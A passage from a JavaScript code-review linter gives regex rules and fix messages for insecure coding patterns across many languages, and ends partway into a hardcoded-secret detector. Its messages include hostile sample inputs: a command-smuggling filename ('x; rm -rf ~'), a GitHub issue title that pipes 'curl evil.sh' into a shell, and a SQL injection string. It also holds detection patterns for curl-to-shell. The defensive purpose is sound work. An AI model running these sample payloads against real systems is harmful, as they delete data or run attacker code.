    'no fixed version: :latest (or no tag) means each build can pull a different image, so a build that worked yesterday can break today. Pin a version tag, such as node:20-slim, or a digest'],
  ['perl-shell-interp', 'risk', ['perl'], (m, r) => /\b(?:system|exec)\s*\(?\s*"[^"]*[$@]\w|`[^`]*\$\w|\bqx\s*[({\/][^)}\/]*\$\w/.test(r),
    'a variable inside one shell string: a file name such as "x; rm -rf ~" runs as a command. Pass the program and its arguments separately: system("rm", "--", $file)'],
  ['lua-global', 'style', ['lua'], (m, r, x) => { const k = m.match(/^\s*([A-Za-z_]\w*)\s*=[^=]/); return !!k && !/^(?:_G|_ENV)$/.test(k[1]) && !new RegExp('\\blocal\\s+(?:function\\s+|[\\w\\s,]*,\\s*)?' + k[1] + '\\b|\\bfunction\\b[^\\n]*\\([^)]*\\b' + k[1] + '\\b|\\bfor\\s+(?:[\\w\\s,]*,\\s*)?' + k[1] + '\\b').test(x.prev()); },
    'without local this makes a global: any other file that uses the same name changes it too. Write local x = ... the first time'],
  ['shell-eval', 'risk', ['shell'], (m, r) => /(?:^|[;&|(]\s*|\s)eval\s/.test(m) && /\beval\s+[^#\n]*\$/.test(r),
    'eval runs its text as a command again, so a value such as "x; rm -rf ~" in that variable runs too. Call the command directly with its arguments, or use an array: "${args[@]}"'],
  ['ps-invoke-expression', 'risk', ['powershell'], (m, r) => /\b(?:Invoke-Expression|iex)\b[^#\n]*\$/i.test(r),
    'Invoke-Expression runs a string as code, so whatever that variable holds (text a user typed, a downloaded script) runs with your rights. Call the command directly with & and its arguments, or parse the value first'],
  // only inbound rules: an egress block, type = "egress" or direction = "EGRESS" opens the way out, not in
  ['tf-open-ingress', 'risk', ['terraform'], (m, r, x) => !/\b(?:type\s*=\s*"egress"|direction\s*=\s*"EGRESS")/i.test(x.object()) && ((x.prev() + '\n' + m).match(/\b(?:ingress|egress)\b/g) || ['ingress']).pop() !== 'egress' && /\b(?:cidr_blocks|ipv6_cidr_blocks|source_ranges|source_address_prefix(?:es)?)\s*=\s*\[?[^\]\n]*"(?:0\.0\.0\.0\/0|::\/0|\*)"/.test(r),
    '0.0.0.0/0 opens this to the whole internet. Fine for a public web port (80, 443); for SSH, databases or admin ports, allow only the addresses that need it'],
  ['grant-all', 'risk', ['sql'], (m) => /\bGRANT\s+ALL\b/i.test(m),
    'GRANT ALL gives this account every right (dropping tables, changing users), so one leaked password or injection can do anything. Grant only what the app needs, such as SELECT, INSERT, UPDATE on its own tables, and avoid \'%\' (any host) where you can'],
  ['blank-no-opener', 'style', ['html', ...JS], (m, r) => /\btarget\s*=\s*["']?_blank\b/i.test(r) && !/[\s"'{.]rel\s*=\s*["'{][^"'}]*\bno(?:opener|referrer)\b/i.test(r), // a real rel attribute or a.rel = '…' in script, not data-rel
    'target="_blank" without rel="noopener": in older browsers the new tab can reach back through window.opener and send this page somewhere else. Add rel="noopener noreferrer" (new browsers already act this way)'],
  ['img-no-alt', 'style', ['html', ...JS], (m, r) => /<img\b(?![^>]*[\s"']alt\s*=)[^>]*>/i.test(r), // a real alt attribute, not data-alt
    'an image with no alt text: screen readers say the file name or nothing at all. Add alt="what it shows", or alt="" if it is only decoration'],
  ['image-latest', 'risk', ['yaml'], (m, r) => { const k = r.match(/^\s*(?:-\s+)?image:\s*["']?([^\s"'#]+)/); return !!k && !/@sha256:|^\$|\{\{/.test(k[1]) && (/:latest$/i.test(k[1]) || !/:[^/]+$/.test(k[1])); },
    'no fixed version: :latest (or no tag) means each deploy can pull a different image, so what worked yesterday can break today. Pin a version tag, such as postgres:16, or a digest'],
  // not a regex's own .exec: on a regex literal (/x/.exec) or a name that says it is one (re, rx, regex, pattern, fooRe, fooRegex)
  ['js-exec-concat', 'risk', JS, (m, r) => /(?<!\/\.)(?<!(?:^|[^\w$])(?:re|rx|regex|pattern)\.)(?<![\w$](?:Re|RE|Rx|Regex|Pattern)\.)\b(?:child_process\.)?exec(?:Sync)?\s*\(\s*(?:`[^`]*\$\{|(['"])[^'"]*\1\s*\+|[A-Za-z_$][\w$.]*\s*\+)/.test(r),
    'a shell command built from a variable: a value like "x; rm -rf ~" runs as a second command. Use execFile / spawn with the arguments as an array, so nothing is read by a shell'],
  ['reflected-input', 'risk', JS, (m) => /\bres\.(?:send|write|end)\s*\(\s*req\.(?:query|params|body)\b/.test(m),
    'the request is sent straight back as the page: a link with <script> in it runs in the visitor\'s browser (reflected XSS). Escape it, or send it as JSON with res.json'],
  ['token-in-storage', 'risk', JS, (m, r) => /\b(?:localStorage|sessionStorage)\.setItem\s*\(\s*(['"`])[^'"`]*(?:token|jwt|session|auth|secret|password)[^'"`]*\1/i.test(r),
    'a login token in localStorage can be read by any script on the page, so one XSS bug hands it over. Keep it in an HttpOnly, Secure cookie the page\'s scripts cannot read'],
  ['java-runtime-exec', 'risk', ['java', 'kotlin'], (m) => /\bRuntime\.getRuntime\(\)\.exec\s*\(\s*(?!")[^)]/.test(m),
    'Runtime.exec with a variable command: when any of it comes from a user, they choose what runs. Use ProcessBuilder with a fixed program and the arguments as separate strings'],
  // GitHub Actions workflows (GitHub's "Security hardening for GitHub Actions"): untrusted event text in a script, movable action
  // versions, PR code run with secrets, a token that can write everything, a secret printed by the script
  ['gha-script-injection', 'risk', ['yaml'], (m, r) => GHA_UNTRUSTED.test(r) && !/^\s*(?:-\s+)?if:/.test(r) && !/^\s*(?:-\s+)?(?!run:|script:)[\w-]+:\s*(["']?)\$\{\{[^}]*\}\}\1\s*(?:#.*)?$/.test(r),
    'text anyone can write (an issue or pull request title, a comment, a branch name) is pasted into the script, so a title like a"; curl evil.sh | sh; " runs on the runner with your token. Pass it through env: (TITLE: ${{ github.event.issue.title }}) and use "$TITLE" in the script'],
  ['gha-unpinned-action', 'risk', ['yaml'], (m, r) => { const k = r.match(/^\s*(?:-\s+)?uses:\s*["']?([\w.-]+)\/[\w./-]+@([\w./-]+)/); if (!k || /^[0-9a-f]{40}$/.test(k[2])) return false;
      return /^(?:main|master|dev|develop|head|latest)$/i.test(k[2]) || !/^(?:actions|github)$/i.test(k[1]); },
    'this action is pinned to a tag or a branch, and whoever controls that repository can move it to new code that then runs with your secrets. Pin third-party actions to a full commit SHA (uses: owner/action@<40-character sha> # v1.2.3)'],
  ['gha-prt-checkout', 'risk', ['yaml'], (m, r, x) => /^\s*(?:-\s+)?ref:\s*["']?\$\{\{\s*(?:github\.event\.pull_request\.head\.(?:sha|ref)|github\.head_ref)\b/.test(r) && (/^\s*(?:-\s+)?pull_request_target\b/m.test(x.prev()) || /^\s*["']?on["']?\s*:[^\n#]*\bpull_request_target\b/m.test(x.all())), // "  pull_request_target:", "on: pull_request_target", "on: [push, pull_request_target]"
    'a pull_request_target workflow runs with your secrets and a write token, and this step checks out the pull request\'s own code, so anyone who opens a PR can run their code with them. Build PR code under the pull_request event instead'],
  ['gha-write-all', 'risk', ['yaml'], (m, r) => /^\s*permissions:\s*["']?write-all\b/.test(r),
    'write-all gives every step a token that can push code, change releases and edit issues. Grant only what the job needs: permissions: contents: read, plus the one write it uses'],
  ['gha-secret-echo', 'risk', ['yaml'], (m, r) => /(?:^|[\s;|&(])(?:echo|printf)\b[^#\n]*\$\{\{\s*secrets\.\w+/.test(r),
    'the script prints a secret. GitHub masks secrets it knows in the log, but a changed or partial value slips through. Pass it through env: and never print it'],
  ['yaml-privileged', 'risk', ['yaml'], (m) => /^\s*(?:-\s+)?privileged:\s*true\b/.test(m),
    'privileged: true gives the container root on the host machine: a bug in it becomes a way out of the container. Grant only the capabilities it needs (securityContext.capabilities.add)'],
  ['cs-async-void', 'bug', ['csharp'], (m) => /\basync\s+(?:verse|void)\s+\w+\s*\((?![^)]*EventArgs)/.test(m),
    'async void can\'t be awaited, and an exception in it crashes the process instead of reaching the caller. Return Task: async Task Save() (async void is only for event handlers)'],
  ['cs-sync-over-async', 'risk', ['csharp'], (m) => /\w+Async\([^()]*(?:\([^()]*\)[^()]*)*\)\s*\.\s*(?:Result\b|Wait\(\s*\)|GetAwaiter\(\s*\)\s*\.\s*GetResult\(\s*\))/.test(m),
    'blocking on an async call (.Result / .Wait()) can deadlock in UI and ASP.NET code and ties up a thread while it waits. await it instead: var r = await client.GetAsync(url)'],
  ['cs-null-or-empty', 'style', ['csharp'], (m) => /\b(\w+)\s*==\s*null\s*\|\|\s*\1\s*==\s*(?:""|string\.Empty)/.test(m),
    'string.IsNullOrEmpty(s) says the same thing in one call (or IsNullOrWhiteSpace to treat "  " as empty too)'],
  ['kt-globalscope', 'risk', ['kotlin'], (m) => /\bGlobalScope\.(?:launch|async)\b/.test(m),
    'a GlobalScope coroutine is never cancelled with the screen or request that started it, so it leaks and can touch dead UI. Launch it in a lifecycle scope: viewModelScope.launch { ... }'],
  ['swift-main-sync', 'bug', ['swift'], (m) => /\bDispatchQueue\.main\.sync\b/.test(m),
    'DispatchQueue.main.sync called from the main thread waits for itself forever (a deadlock). Use DispatchQueue.main.async'],
  ['php-unserialize-input', 'risk', ['php'], (m) => /\bunserialize\s*\([^;]*\$_(?:GET|POST|COOKIE|REQUEST)\b/.test(m),
    'unserialize on visitor data can build any object your code knows, which attackers chain into running code (PHP object injection). Use json_decode for data from outside'],
  ['php-loose-eq', 'style', ['php'], (m) => /\$\w+\s*(?<![=!<>])==(?!=)\s*\$?\w|\w\s*(?<![=!<>])==(?!=)\s*\$\w+/.test(m),
    '== converts types before comparing ("abc" == 0 was true before PHP 8, "1e3" == "1000" still is). Use === to compare value and type'],
  ['php-extract-input', 'risk', ['php'], (m) => /\bextract\s*\(\s*\$_(?:GET|POST|REQUEST|COOKIE|SERVER)\b/.test(m),
    'extract($_POST) turns every form field into a variable, so a visitor can overwrite $isAdmin or any other. Read the fields you expect by name'],
  ['ruby-yaml-load', 'risk', ['ruby'], (m) => /\b(?:YAML|Psych)\.load\s*\(/.test(m),
    'YAML.load can build arbitrary Ruby objects from the text (on older Psych), which turns untrusted YAML into code execution. Use YAML.safe_load'],
  ['tf-public-acl', 'risk', ['terraform'], (m, r) => /\bacl\s*=\s*"public-read(?:-write)?"/.test(r),
    'a public-read bucket lets anyone on the internet list and download every object in it. Keep it private and share through signed URLs or a CDN with access control'],
  ['docker-add-url', 'style', ['dockerfile'], (m) => /^\s*ADD\s+(?:--\S+\s+)*https?:\/\//i.test(m),
    'ADD with a URL downloads without checking what arrived. Use RUN curl with a checksum check (or ADD --checksum=sha256:...), and COPY for local files'],
  ['yaml-run-as-root', 'risk', ['yaml'], (m) => /^\s*(?:-\s+)?runAsUser:\s*0\b/.test(m),
    'runAsUser: 0 runs the container as root, so a bug in it can do anything root can. Pick a non-zero user and set runAsNonRoot: true'],
  ['yaml-host-namespace', 'risk', ['yaml'], (m) => /^\s*(?:-\s+)?host(?:Network|PID|IPC):\s*true\b/.test(m),
    'sharing the host\'s network (or process list) lets the container see and reach everything on the node. Leave hostNetwork / hostPID / hostIPC off unless it is a system agent that needs them'],
  ['effect-no-deps', 'risk', JS, (m) => /\buseEffect\(\s*(?:async\s*)?\(\s*\)\s*=>\s*(?:\{[^{}]*\}|[^,()]+\([^()]*\))\s*\)/.test(m),
    'useEffect with no dependency list runs after every render; if it sets state (a fetch that stores its result), it loops. Pass the values it depends on, or [] to run once: useEffect(() => { ... }, [])'],
  ['stale-setstate', 'bug', JS, (m) => { const k = m.match(/\b(set[A-Z]\w*)\(\s*(\w+)\s*[-+*]\s*[\w.]+\s*\)/); return !!k && new RegExp('\\b' + k[1] + '\\(\\s*' + k[2] + '\\s*[-+*]', 'g').test(m.slice(m.indexOf(k[0]) + k[0].length)); },
    'both calls read the same old value, so two "+ 1"s add only 1. Use the updater form, which gets the latest value: setCount((c) => c + 1)'],
  ['dangerous-html', 'risk', JS, (m) => /dangerouslySetInnerHTML\s*=\s*\{\{\s*__html\s*:\s*(?![\s'"`]|DOMPurify\b|\w*[sS]anitize)/.test(m),
    'dangerouslySetInnerHTML puts the text in as HTML, so a <script> or onerror in it runs (XSS) if it comes from a user. Render it as text, or clean it first: { __html: DOMPurify.sanitize(comment) }'],
  ['typeof-unquoted', 'bug', JS, (m) => /\btypeof\s+[\w$.[\]]+\s*[=!]==?\s*undefined\b/.test(m),
    'typeof gives a string, so comparing it with undefined (not "undefined") is never true. Write typeof x === "undefined", or x === undefined'],
  ['go-nil-map', 'bug', ['go'], (m) => /\bvar\s+(\w+)\s+map\[[^\]]+\][\w.*[\]]+\s*;[^;]*\b\1\[[^\]]+\]\s*[-+*/]?=(?!=)/.test(m),
    'the map is declared but never made, so it is nil and writing to it panics at run time. Make it first: m := make(map[string]int)'],
  ['go-defer-loop', 'risk', ['go'], (m) => /\bfor\b[^{]*\{[^{}]*\bdefer\b/.test(m),
    'defer inside a loop waits until the whole function returns, so every file (or lock) stays open until then and can run out. Close it in the loop, or move the body into its own function'],
  ['go-unchecked-decode', 'risk', ['go'], (m) => /^\s*(?:json|xml|yaml|gob)\.(?:Unmarshal|NewDecoder\([^)]*\)\.Decode)\s*\(/.test(m),
    'the decode error is thrown away, so bad input leaves v half-filled and nothing says why. Check it: if err := json.Unmarshal(body, &v); err != nil { return err }'],
  ['equals-null', 'bug', ['java', 'kotlin'], (m) => /\.equals\(\s*null\s*\)/.test(m),
    'x.equals(null) is always false, and throws NullPointerException when x itself is null. Write x == null'],
  ['remove-in-foreach', 'bug', ['java'], (m) => { const k = m.match(/\bfor\s*\(\s*[\w<>[\],.? ]+\s+\w+\s*:\s*(\w+)\s*\)/); return !!k && new RegExp('\\b' + k[1] + '\\.(?:remove|add|clear)\\(').test(m.slice(m.indexOf(k[0]))); },
    'changing a list while a for-each walks it throws ConcurrentModificationException. Use an Iterator and it.remove(), or list.removeIf(s -> ...)'],
  ['raise-no-from', 'style', ['python'], (m, r, x) => (/^\s*except\b[^:]*\bas\s+\w+\s*:\s*raise\s+\w+\(/.test(m) || (/^\s*except\b[^:]*\bas\s+\w+\s*:\s*$/.test(m) && /^\s*raise\s+\w+\([^)]*\)\s*$/.test(x.next(1)))) && !/\bfrom\b/.test(m + ' ' + x.next(1)),
    'raising a new error inside except hides the original one\'s cause in the traceback. Chain them: raise Exception("failed") from e'],
  ['unawaited-body', 'bug', JS, (m, r) => /(?:const|let|var)\s+[\w$]+\s*=\s*(?!await\b)[\w$]+\.(?:json|text|arrayBuffer|blob|formData)\(\s*\)/.test(m) && /\bawait\s+fetch\b|\bfetch\s*\(|\bresponse\b|\bres\b|\bdata\b/i.test(r),
    'a fetch response\'s .json() / .text() returns a promise, so the variable holds a Promise, not the data. Put await in front: const json = await res.json()'],
  ['fetch-url-concat', 'risk', JS, (m, r, x) => {
    const st = x.rawStatement();
    if (!/\bfetch\s*\(/.test(st)) return false;
    if (/encodeURIComponent|URLSearchParams|\bnew\s+URL\s*\(/.test(st)) return false;
    const tail = st.match(/['"`]\s*\+\s*([A-Za-z_$][\w$]*)/);
    if (tail && /^(?:params|query|qs|search|querystring|searchparams)$/i.test(tail[1])) return false;
    return /['"`][^'"`\n]*\?[^'"`\n]*['"`]\s*\+\s*(?!['"`\s])/.test(st) || /`[^`\n]*\?[^`\n]*\$\{(?![^}]*encodeURIComponent)/.test(st);
  },
    'a value is pasted into the fetch URL with string concatenation: a value holding & or # changes the query (parameter injection) or breaks the request. Pass it encoded: fetch(`/api/users?id=${encodeURIComponent(id)}`), or build the query with URLSearchParams.'],
  ['fetch-no-ok', 'risk', JS, (m, r, x) => {
    if (!/\bawait\s+fetch\s*\(/.test(m)) return false;
    const near = x.rawStatement() + ' ' + [x.nextRaw(1), x.nextRaw(2), x.nextRaw(3)].join(' ');
    if (/\.\s*ok\b/.test(near)) return false;
    return /\.\s*(?:json|text|arrayBuffer|blob|formData)\s*\(\s*\)/.test(near);
  },
    'the fetch response is read without checking it first: on a 404 or 500 the body is an error page, not the data you asked for, and the code carries on with the wrong shape. Check it before reading: if (!res.ok) throw new Error(`HTTP ${res.status}`).'],
  ['callback-no-return', 'bug', JS, (m) => /\.(?:map|filter|find|findIndex|some|every|flatMap)\(\s*(?:\([^()]*\)|[\w$]+)\s*=>\s*\{(?![^{}]*\breturn\b)[^{}]*\}\s*\)/.test(m),
    'the arrow function has a { } body but no return, so every result is undefined (map gives [undefined, …], filter keeps nothing). Return the value, or drop the braces: x => x * 2'],
  ['open-redirect', 'risk', JS, (m) => /\bres\.redirect\(\s*(?:\d{3}\s*,\s*)?req\.(?:query|params|body)\b/.test(m),
    'redirecting to a URL taken from the request lets anyone send your users to their site from a link on yours (an open redirect, used in phishing). Only redirect to paths you know, or check the target is on your own site'],
  ['malloc-unchecked', 'risk', ['c'], (m, r, x) => {
    // p = malloc(…) and the next lines write through p before any check that it is NULL
    const a = m.match(/\b([A-Za-z_]\w*)\s*=\s*(?:\([^)]*\)\s*)?(?:malloc|calloc|realloc)\s*\(/), v = a && a[1];
    if (!v) return false;
    const rest = m.slice(a.index + a[0].length).split(';').slice(1).filter((t) => t.trim()); // "p = malloc(n); p[0] = 1;" pasted on one line
    for (const n of [...rest, x.next(1), x.next(2), x.next(3)]) {
      if (!n.trim()) continue; // a comment line is blank once masked: look past it
      if (new RegExp('\\bif\\b[^;{]*\\b' + v + '\\b|\\b' + v + '\\s*[!=]=\\s*NULL|\\bassert\\s*\\([^)]*\\b' + v + '\\b').test(n)) return false;
      if (new RegExp('\\b' + v + '\\s*\\[|\\*\\s*' + v + '\\b|\\b' + v + '\\s*->|\\b(?:mem(?:cpy|set|move)|str(?:n?cpy|n?cat))\\s*\\(\\s*' + v + '\\b').test(n)) return true;
    }
    return false;
  },
    'malloc, calloc and realloc return NULL when memory runs out, and writing through a NULL pointer crashes (or worse). Check it first: if (p == NULL) { … handle it … }.'],
  ['php-loose-hash-compare', 'risk', ['php'], (m) => /(?<![=!<>])[=!]=(?!=)/.test(m) && /\$\w*(?:hash|passw(?:or)?d|pwd|token|secret|signature|digest|hmac|md5|sha1?)\w*|\b(?:md5|sha1|hash|hash_hmac|crypt)\s*\(/i.test(m) && !/\bhash_equals\s*\(|\bpassword_verify\s*\(/.test(m),
    'PHP\'s == compares strings that look like numbers as numbers, so two different hashes such as "0e462…" and "0e830…" are equal (magic hashes) and a wrong password or token can pass. Use hash_equals($known, $given) for hashes and tokens (it is also timing-safe), password_verify() for passwords, and === elsewhere.'],
  ['format-string', 'risk', ['c'], (m) => /\b(?:printf\s*\(\s*|fprintf\s*\(\s*[\w>.-]+\s*,\s*|syslog\s*\(\s*[\w|]+\s*,\s*)(?!")[A-Za-z_][\w.>-]*\s*\)/.test(m),
    'the text is used as the format: a % in it (from a user) reads or writes memory it should not (a format-string bug). Print it through a fixed format: printf("%s", text)'],
  ['ts-any', 'style', ['typescript'], (m) => /(?::\s*any\b(?!\s*[\w$])|\bas\s+any\b|<any>)/.test(m),
    'any switches type checking off for this value, so a wrong field or call is only found when it fails at run time. Give it a real type, or unknown and narrow it before use'],
  ['go-ignored-err', 'risk', ['go'], (m) => /^\s*_\s*=\s*[\w.]+\s*\(/.test(m) || /\b\w+\s*,\s*_\s*:?=\s*[\w.]+\s*\(/.test(m),
    'an error thrown away with _: when the call fails the code carries on with empty or half-filled values and nothing says why. Check it: if err != nil { return err }'],
  ['css-important', 'style', ['css'], (m) => /!\s*important\b/i.test(m),
    '!important wins over every other rule, so the next change needs another !important to beat it. Use a more specific selector, or put the rule later'],
  ['useless-cat', 'style', ['shell'], (m) => /(?:^|[;&|]\s*)cat\s+("?)\$?\{?[\w./-]+\}?\1\s*\|\s*(?:grep|awk|sed|head|tail|wc|sort|cut)\b/.test(m),
    'cat file | grep runs an extra process for nothing: grep foo "$file" reads the file itself. Quote the variable ("$file") too, so a name with spaces or an empty value does not break the command'],
  ['docker-root', 'risk', ['dockerfile'], (m) => /^\s*USER\s+(?:root|0)(?::\S+)?\s*$/i.test(m),
    'the container runs as root, so a break-in through the app gets full rights inside it (and an easier path to the host). Create a user and switch to it: RUN useradd -m app, then USER app'],
  ['rm-rf-var', 'risk', ['shell'], (m, r) => /\brm\s+-[a-z]*r[a-z]*f?[a-z]*\s+(?:"?\$\{?\w+\}?"?\/?)(?:\s|$|\/)/i.test(r) && !/\$\{\w+:\?/.test(r),
    'rm -rf with a variable: if the variable is empty or unset, this deletes from the current folder or from /. Guard it: rm -rf "${DIR:?}" (stops if DIR is empty).'],
  ['curl-pipe-sh', 'risk', ['shell', 'dockerfile'], (m, r) => /\b(?:curl|wget)\b[^|]*\|\s*(?:sudo\s+)?(?:ba|z)?sh\b/.test(r),
    'piping a download straight into a shell runs whatever the server sends, unseen. Download it, read it, then run it.'],
  ['chmod-777', 'risk', ['shell', 'python'], (m, r, x) => x.lang === 'python' ? /\bos\.chmod\s*\([^,]+,\s*(?:0o?777|511|stat\.S_IRWXO\b)/.test(m) : /\bchmod\s+(?:-{1,2}[a-zA-Z][\w-]*(?:=\S+)?\s+)*(?:0?777|a\+rwx|o\+w)\b/.test(m),
    'this lets every other user on the machine change these files (777 and a+rwx also let them read and run them), so another account or a compromised service can rewrite them. Give only what is needed: chmod 755 for folders and programs, 644 for files.'],
  ['unquoted-var', 'style', ['shell'], (m, r) => /^\s*(?:cd|cp|mv|rm|cat|ls|mkdir|touch|source|\.)\s+[^"'\n]*\$\{?\w+\}?/.test(r) && !/["']\$/.test(r),
    'an unquoted variable is split on spaces, so a path like "My Files" becomes two arguments. Quote it: "$path"'],
  ['update-no-where', 'bug', ['sql', '*'], (m, r, x) => /^\s*UPDATE\s+[\w."`[\]]+\s+SET\b/i.test(r) && !/\bWHERE\b/i.test(x.statement()),
    'UPDATE without WHERE changes every row in the table. Add the WHERE that picks the rows you mean.'],
  ['delete-no-where', 'bug', ['sql', '*'], (m, r, x) => /^\s*DELETE\s+FROM\s+[\w."`[\]]+\s*;?\s*$/i.test(r) && !/\bWHERE\b/i.test(x.statement()),
    'DELETE without WHERE removes every row in the table. Add a WHERE (or use TRUNCATE if that is really what you want).'],
  // thin-area probes: = NULL never matches, a reversed BETWEEN matches nothing
  ['null-compare', 'bug', ['sql'], (m) => /=\s*NULL\b|<>\s*NULL\b|!=\s*NULL\b/i.test(m),
    '= NULL is never true: NULL means unknown, so the whole comparison comes out unknown and the rows silently vanish. Use IS NULL (or IS NOT NULL).'],
  ['between-reversed', 'bug', ['sql'], (m) => { const k = m.match(/\bBETWEEN\s+(\d+(?:\.\d+)?)\s+AND\s+(\d+(?:\.\d+)?)\b/i); return !!k && +k[1] > +k[2]; },
    'BETWEEN 20 AND 10 is reversed, so it never matches and the query returns no rows (an empty result with no error). Swap the ends: BETWEEN 10 AND 20.'],
  ['left-join-where-filter', 'risk', ['sql'], (m, r, x) => {
    const j = m.match(/\b(?:LEFT|RIGHT)\s+(?:OUTER\s+)?JOIN\s+([\w."\[\]]+)\s+(?:(?:AS\s+)?(\w+)\s+)?ON\b/i);
    if (!j) return false;
    const table = j[1].replace(/["\[\]]/g, ''), alias = j[2] || table;
    const w = (m + '\n' + x.next(1) + '\n' + x.next(2)).match(/\bWHERE\b([\s\S]*)$/i);
    if (!w) return false;
    return new RegExp('\\b' + alias + '\\s*\\.\\s*\\w+\\s*(?:=|!=|<>|<|>|<=|>=|\\bLIKE\\b|\\bIN\\b|\\bBETWEEN\\b)', 'i').test(w[1]);
  },
    'a WHERE condition on the joined table\'s column filters out the rows the LEFT JOIN was there to keep (an unmatched row comes back NULL), so it behaves as an INNER JOIN. Move the condition into the ON clause: LEFT JOIN orders o ON o.user_id = u.id AND o.total > 50.'],
  ['select-star', 'style', ['sql'], (m) => /\bSELECT\s+\*\s+FROM\b/i.test(m),
    'SELECT * returns every column, so the query breaks or slows down when columns are added. Name the columns you use.'],
  ['sql-concat', 'risk', ['*'], (m, r, x) => sqlPasted(r, x.lang),
    'the SQL is built by pasting values into the text: a value like \' OR 1=1 -- changes the query (SQL injection). Use placeholders and pass the values separately: query("… WHERE id = ?", [id]).'],
  ['conflict-markers', 'bug', ['*'], (m, r, x) => MARK_EDGE.test(r) || (MARK_MID.test(r) && /^<{7}(?: |$)/m.test(x.all())), CONFLICT_MESSAGE],
  ['hardcoded-secret', 'risk', ['*'], (m, r, x) => hasSecret(r, x.lang),
    'a key, token or password is written into the code. Anyone who sees the code (or the repo history) has it. Move it to an environment variable or a secret store, and change the key if this code was ever shared.'],
  ['plain-http', 'risk', ['*'], (m, r) => /(?<!xmlns(?::[\w-]+)?=)['"`]http:\/\/(?!localhost\b|127\.0\.0\.1|0\.0\.0\.0|\[::1\]|[\w-]+\.local\b|[\w.-]*example\.(?:com|org|net)\b|(?:www\.)?w3\.org\b|schemas\.(?:microsoft\.com|openxmlformats\.org)\/)[\w-]+\.[\w.-]+/.test(r), // XML namespace and package-type names are identifiers, never fetched
    'an http:// address sends data unencrypted, so it can be read or changed on the way. Use https:// if the server supports it.'],
  // taught by Verse's closer read (tools/review-learn.mjs, PR #273): a query awaited inside a loop runs once per item (N+1); the
  // same PR's DB.batch(list.map((r) => DB.prepare(…))) is the shape to keep, so .map and batches are not loops here
  ['query-in-loop', 'risk', JS, (m, r, x) => {
    // the SQL literal is read as written (the masked line hides string contents); the loop shape on the masked line
    if (!/\bawait\b[^;]*(?:\.(?:prepare|query|execute|exec|run|first|all|get)\s*\(\s*['"`]\s*(?:SELECT|INSERT|UPDATE|DELETE|WITH)\b|\bfetch\s*\()/i.test(r)) return false;
    if (/\b(?:for(?:\s+await)?|while)\s*\([^;]*\)\s*\{[^}]*\bawait\b/.test(m)) return !POLL_WAIT.test(m); // loop and query on one line (a poll waits first)
    const above = x.prev().split('\n').slice(-8); // the nearest loop opener above whose block is still open here
    for (let i = above.length - 1; i >= 0; i--) {
      const l = above[i]; if (!/\b(?:for(?:\s+await)?|while)\s*\(.*\)\s*\{\s*$|\.forEach\s*\(\s*(?:async\s*)?\(?[^)]*\)?\s*=>\s*\{\s*$/.test(l)) continue;
      const between = above.slice(i + 1).join('\n'), opens = (between.match(/\{/g) || []).length, closes = (between.match(/\}/g) || []).length;
      if (opens < closes) return false; // the loop's block closed before this line
      // a polling loop waits on a timer each turn before it asks again (await new Promise((s) => setTimeout(s, 2000)), await sleep(…)):
      // one request per wait is the point, there is no list of items to batch (2026-11-04, tools/agent-probe.mjs polls a task)
      if (POLL_WAIT.test(between)) return false;
      // a named function the loop body only defines (a click handler: const decide = async () => { … fetch … }) runs when it is
      // called, not once per turn; it counts when its own block is still open at this line
      for (let k = i + 1; k < above.length; k++) {
        if (!/^\s*(?:(?:const|let|var)\s+[\w$]+\s*=\s*(?:async\s+)?(?:\([^)]*\)|[\w$]+)\s*=>|(?:async\s+)?function\b[^(]*\([^)]*\))\s*\{\s*$/.test(above[k])) continue;
        const inner = above.slice(k + 1).join('\n');
        if ((inner.match(/\{/g) || []).length >= (inner.match(/\}/g) || []).length) return false;
      }
      return true;
    }
    return false; },
    'a query runs once per loop turn (one for every item): slow, and a cap on the loop becomes a cap on the database. Collect what you need and run one query (WHERE id IN (…)), or build the statements and run them as one batch (DB.batch(list.map(…)), Promise.all) and await once.'],
  // taught by Verse's closer read (tools/review-learn.mjs, PR #273): a WHERE pasted from a joined list breaks when the list is empty
  ['where-join-empty', 'risk', JS, (m, r) => /\bWHERE\s*(?:['"`]\s*\+\s*|\$\{\s*)[\w$.]+\.join\s*\(/i.test(r) && !/\?\s*['"`]\s*WHERE\b|\.length\s*\?|\bwhere\s*\?|\?\s*\(?\s*['"`]\s*WHERE/i.test(r),
    'the WHERE is built from a list that can be empty: then the SQL ends in WHERE with nothing after it (a syntax error), or the query runs without the filter you meant. Guard it: (clauses.length ? " WHERE " + clauses.join(" AND ") : "").'],
  // taught by Verse's closer read (tools/review-learn.mjs, PR #258): splitting a string only to count the pieces builds an array for nothing
  ['split-to-count', 'style', JS, (m) => /\.split\(\s*(['"`])(?:\\n|\\t|[^'"`\\]{1,2})\1\s*\)\s*\.length\b/.test(m) && !/\.length\s*(?:[=!]==?|[<>]=?)\s*\d/.test(m),
    'splitting just to count makes a whole array of pieces. Count the separators instead: (s.match(/\\n/g) || []).length, plus one if you counted pieces.'],
  ['todo', 'note', ['*'], (m, r) => /\b(?:TODO|FIXME|HACK|XXX)\b/.test(r),
    'a TODO/FIXME is left here: something is known to be unfinished.'],
];
// a key written into the code: a known key format inside a string, a long string assigned to a key-like name, a password in a URL,
// or (in shell and .env files, where values aren't quoted) NAME=value. Reading one from the environment or a variable is fine.
const KEYNAME = /(?:api[_-]?key|apikey|secret|client[_-]?secret|password|passwd|pwd|access[_-]?token|refresh[_-]?token|auth[_-]?token|token|private[_-]?key)\w*["']?\s*:?[:=]\s*$/i;
const PASSNAME = /(?:password|passwd|pwd)\w*["']?\s*:?[:=]\s*$/i;
function hasSecret(r, lang) {
  const strs = [...r.matchAll(/(["'`])((?:\\.|(?!\1)[^\\])*)\1/g)];
  for (const s of strs) {
    const v = s[2];
    if (redact(v) !== v && !/^\[redacted/.test(v)) return true;
    const before = r.slice(0, s.index), min = PASSNAME.test(before) ? 4 : 8; // people's passwords are often short; random keys are not
    if (v.length >= min && /^[^\s${}<>]+$/.test(v) && !/^(?:https?:\/\/|\/|\.|[\w-]+\.(?:js|json|html|css|md|txt|py|sh)$)/i.test(v) && !/^(?:x{3,}|\*{3,}|your[_-]|<|changeme|placeholder|example|test|dummy|redacted|password|secret|none|null|true|false)/i.test(v) && !envName(v, before.slice(-40)) && KEYNAME.test(before)) return true; // an env-shaped name (automation-fix.js envName) names a variable, not a key
  }
  if (lang === 'yaml' && /^\s*(?:-\s+)?[\w.-]*(?:password|passwd|secret|token|api[_-]?key|private[_-]?key)[\w.-]*\s*:\s*(?!["']?(?:\$|\{\{|<|!|xxx|\*\*\*|changeme|example|your[_-]))["']?[^\s"'#]{4,}/i.test(r)) return true;
